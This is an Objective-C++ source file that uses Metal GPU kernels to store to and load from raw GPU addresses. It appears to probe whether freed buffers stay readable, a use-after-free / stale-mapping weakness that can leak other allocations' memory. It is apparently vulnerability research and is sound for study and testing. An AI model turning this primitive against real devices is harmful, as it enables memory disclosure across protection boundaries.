#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#include <mach/mach_time.h>
#include <vector>
#include <string>

static NSString* const kD2Shader = @R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void d2_store(const device uint64_t* addrs [[buffer(0)]],
                     constant uint64_t& baseValue [[buffer(1)]],
                     constant uint32_t& count [[buffer(2)]],
                     uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    volatile device uint64_t* p = (volatile device uint64_t*)(uintptr_t)addrs[tid];
    *p = baseValue + (uint64_t)tid;
}
kernel void d2_load(const device uint64_t* addrs [[buffer(0)]],
                    constant uint32_t& count [[buffer(1)]],
                    device uint64_t* outVals [[buffer(2)]],
                    uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    volatile device uint64_t* p = (volatile device uint64_t*)(uintptr_t)addrs[tid];
    outVals[tid] = *p;
}
)MSL";

static double D2TicksUs(uint64_t dt) {
    static mach_timebase_info_data_t tb = {0, 0};
    if (tb.denom == 0) mach_timebase_info(&tb);
    return (double)dt * (double)tb.numer / (double)tb.denom / 1000.0;
}

static NSString* RunOneSweep(id<MTLDevice> dev, uint32_t delayUs, uint32_t trials, uint32_t victimBytes) {
    NSError* err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithSource:kD2Shader options:nil error:&err];
    id<MTLComputePipelineState> pS = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"d2_store"] error:&err];
    id<MTLComputePipelineState> pL = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"d2_load"] error:&err];
    uint32_t pages = victimBytes / 16384;
    id<MTLBuffer> addrBuf = [dev newBufferWithLength:pages*8 options:MTLResourceStorageModeShared];
    id<MTLBuffer> outBuf = [dev newBufferWithLength:pages*8 options:MTLResourceStorageModeShared];
    id<MTLCommandQueue> q = [dev newCommandQueue];

    auto runK = [&](bool store, uint64_t base) -> int {
        uint32_t c = pages;
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        if (store) {
            [e setComputePipelineState:pS];
            [e setBuffer:addrBuf offset:0 atIndex:0];
            [e setBytes:&base length:8 atIndex:1];
            [e setBytes:&c length:4 atIndex:2];
        } else {
            [e setComputePipelineState:pL];
            [e setBuffer:addrBuf offset:0 atIndex:0];
            [e setBytes:&c length:4 atIndex:1];
            [e setBuffer:outBuf offset:0 atIndex:2];
        }
        [e dispatchThreads:MTLSizeMake(pages,1,1) threadsPerThreadgroup:MTLSizeMake(pages,1,1)];
        [e endEncoding];
        [cb commit];
        [cb waitUntilCompleted];
        return cb.status == MTLCommandBufferStatusCompleted ? 1 : 0;
    };

    uint32_t warmSameVA = 0, zeroCnt = 0, otherCnt = 0;
    uint32_t vaMatchB2 = 0, loadGotB2 = 0, loadGotWarm = 0, loadGotZero = 0, loadGotOther = 0;
    for (uint32_t t = 0; t < trials; ++t) {
        uint64_t warmBase = 0xABCD000000000000ULL | ((uint64_t)(t & 0xFFFF) << 16);
        std::vector<uint64_t> vas(pages, 0);
        uint64_t v0 = 0;
        __weak id<MTLBuffer> weakV = nil;
        {
            @autoreleasepool {
                id<MTLBuffer> v = [dev newBufferWithLength:victimBytes options:MTLResourceStorageModeShared];
                weakV = v;
                v0 = v.gpuAddress;
                for (uint32_t i = 0; i < pages; ++i) vas[i] = v0 + i*16384;
                memcpy(addrBuf.contents, vas.data(), pages*8);
                runK(true, warmBase); // raw store with v NOT bound via useResource -> tests pure shared mapping!
                volatile uint64_t* cp = (volatile uint64_t*)v.contents;
                uint32_t okc = 0; for (uint32_t i=0;i<pages;++i) if (cp[i*2048] == warmBase+i) okc++;
                if (okc < pages) {
                    // fall back to explicit useResource warm
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
                    uint64_t b = warmBase; uint32_t cnt = pages;
                    [e setComputePipelineState:pS]; [e setBuffer:addrBuf offset:0 atIndex:0];
                    [e setBytes:&b length:8 atIndex:1]; [e setBytes:&cnt length:4 atIndex:2];
                    [e useResource:v usage:MTLResourceUsageWrite];
                    [e dispatchThreads:MTLSizeMake(pages,1,1) threadsPerThreadgroup:MTLSizeMake(pages,1,1)];
                    [e endEncoding]; [cb commit]; [cb waitUntilCompleted];
                }
                v = nil;
            }
        }
        if (delayUs > 0) usleep(delayUs);

        // Allocate b2 same size immediately and write b2 canary via CPU (no GPU store on b2).
        id<MTLBuffer> b2 = [dev newBufferWithLength:victimBytes options:MTLResourceStorageModeShared];
        uint64_t b2va = b2.gpuAddress;
        uint64_t b2Base = 0xB222000000000000ULL | ((uint64_t)(t & 0xFFFF) << 16);
        volatile uint64_t* bp = (volatile uint64_t*)b2.contents;
        for (uint32_t i = 0; i < pages; ++i) bp[i*2048] = b2Base + i;
        if (b2va == v0) vaMatchB2++;

        memcpy(addrBuf.contents, vas.data(), pages*8);
        int lst = runK(false, 0);
        uint64_t* o = (uint64_t*)outBuf.contents;
        for (uint32_t i = 0; i < pages; ++i) {
            uint64_t val = o[i];
            if (lst == 1) {
                if (val == warmBase + i) loadGotWarm++;
                else if (val == b2Base + i) loadGotB2++;
                else if (val == 0) loadGotZero++;
                else loadGotOther++;
            } else loadGotOther++;
        }
        b2 = nil;
        (void)weakV; (void)zeroCnt; (void)otherCnt; (void)warmSameVA;
    }
    uint64_t slots = (uint64_t)trials * pages;
    return [NSString stringWithFormat:@"delay=%uus size=%u trials=%u slots=%llu | loadWarm=%llu(%.1f%%) loadB2diffVA=%llu loadZero=%llu loadOther=%llu | b2VAeqVictim=%u/%u",
        delayUs, victimBytes, trials, slots, (unsigned long long)loadGotWarm, 100.0*loadGotWarm/slots, (unsigned long long)loadGotB2, (unsigned long long)loadGotZero, (unsigned long long)loadGotOther, vaMatchB2, trials];
}

extern "C" NSString* UATRunUnmapSweep(uint32_t victimBytes) {
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        NSMutableString* out = [NSMutableString string];
        uint32_t delays[] = {0, 50, 200, 1000, 10000, 50000};
        for (uint32_t d : delays) {
            [out appendString:RunOneSweep(dev, d, 100, victimBytes)];
            [out appendString:@"\n"];
        }
        return out;
    }
}
